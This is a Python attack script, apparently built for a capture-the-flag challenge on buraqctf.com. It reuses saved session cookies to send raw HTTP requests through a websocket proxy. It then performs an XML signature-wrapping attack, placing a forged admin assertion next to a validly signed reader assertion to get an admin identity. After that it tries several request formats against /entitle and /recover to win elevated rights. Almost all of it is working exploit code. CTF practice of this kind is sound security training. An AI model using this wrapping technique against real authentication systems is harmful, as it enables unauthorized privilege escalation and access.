import asyncio, http.cookiejar, json, os, sys, websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def raw_ws_req(raw_http):
    for attempt in range(3):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                await ws.send(raw_http.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                return resp.decode('utf-8', errors='replace')
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(3)
            else:
                return f'ERROR: {e}'

async def main():
    # Get assertion and admin identity
    r = await raw_ws_req('POST /assertion HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}')
    xml = json.loads(r.split('\r\n\r\n', 1)[1])['xml']
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text

    # Get admin identity using wrapping
    wrapped = json.dumps({"xml": f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role></Assertion></Envelope>'})
    await asyncio.sleep(0.5)
    r = await raw_ws_req(f'POST /verify HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(wrapped)}\r\nConnection: close\r\n\r\n{wrapped}')
    admin_id = json.loads(r.split('\r\n\r\n', 1)[1])['identity']
    print(f'Admin ID: {admin_id}')
    
    # Get reader identity
    verify_body = json.dumps({"xml": xml})
    await asyncio.sleep(0.5)
    r = await raw_ws_req(f'POST /verify HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(verify_body)}\r\nConnection: close\r\n\r\n{verify_body}')
    reader_id = json.loads(r.split('\r\n\r\n', 1)[1])['identity']
    
    ns = 'urn:archive:entitlements'
    ent_xml = f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
    
    # Try different raw requests to /entitle
    tests = []
    
    # 1. Normal JSON POST
    body = json.dumps({"identity": admin_id, "xml": ent_xml})
    tests.append(("json POST", f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}'))
    
    # 2. POST with just XML body (no JSON wrapping)
    tests.append(("raw XML POST", f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/xml\r\nContent-Length: {len(ent_xml)}\r\nConnection: close\r\n\r\n{ent_xml}'))
    
    # 3. Try application/x-www-form-urlencoded
    import urllib.parse
    form = urllib.parse.urlencode({"identity": admin_id, "xml": ent_xml})
    tests.append(("form POST", f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(form)}\r\nConnection: close\r\n\r\n{form}'))
    
    # 4. Try with query parameters
    q = urllib.parse.urlencode({"identity": admin_id, "xml": ent_xml})
    tests.append(("query GET", f'GET /entitle?{q} HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n'))
    
    # 5. Try different field names
    body5 = json.dumps({"token": admin_id, "entitlement_xml": ent_xml})
    tests.append(("token field", f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(body5)}\r\nConnection: close\r\n\r\n{body5}'))
    
    # 6. Try with the XML containing no namespace
    body6 = json.dumps({"identity": admin_id, "xml": "<Rights><Right>sealed-read</Right></Rights>"})
    tests.append(("no ns", f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(body6)}\r\nConnection: close\r\n\r\n{body6}'))
    
    # 7. Try /entitle with the original assertion xml
    body7 = json.dumps({"identity": reader_id, "xml": xml})
    tests.append(("reader+assertion", f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(body7)}\r\nConnection: close\r\n\r\n{body7}'))
    
    for name, raw in tests:
        await asyncio.sleep(1)
        r = await raw_ws_req(raw)
        status_line = r.split('\r\n')[0] if r else 'empty'
        body_resp = r.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in r else ''
        print(f'{name}: {status_line} -> {body_resp[:200]}')
    
    # Also try /recover with various formats
    print("\n=== /recover tests ===")
    recover_tests = [
        ("json normal", json.dumps({"entitlement": admin_id})),
        ("json token", json.dumps({"token": admin_id})),
        ("json identity", json.dumps({"identity": admin_id})),
        ("json xml", json.dumps({"xml": xml})),
    ]
    for name, body in recover_tests:
        await asyncio.sleep(1)
        r = await raw_ws_req(f'POST /recover HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}')
        status_line = r.split('\r\n')[0] if r else 'empty'
        body_resp = r.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in r else ''
        print(f'{name}: {status_line} -> {body_resp[:200]}')

asyncio.run(main())
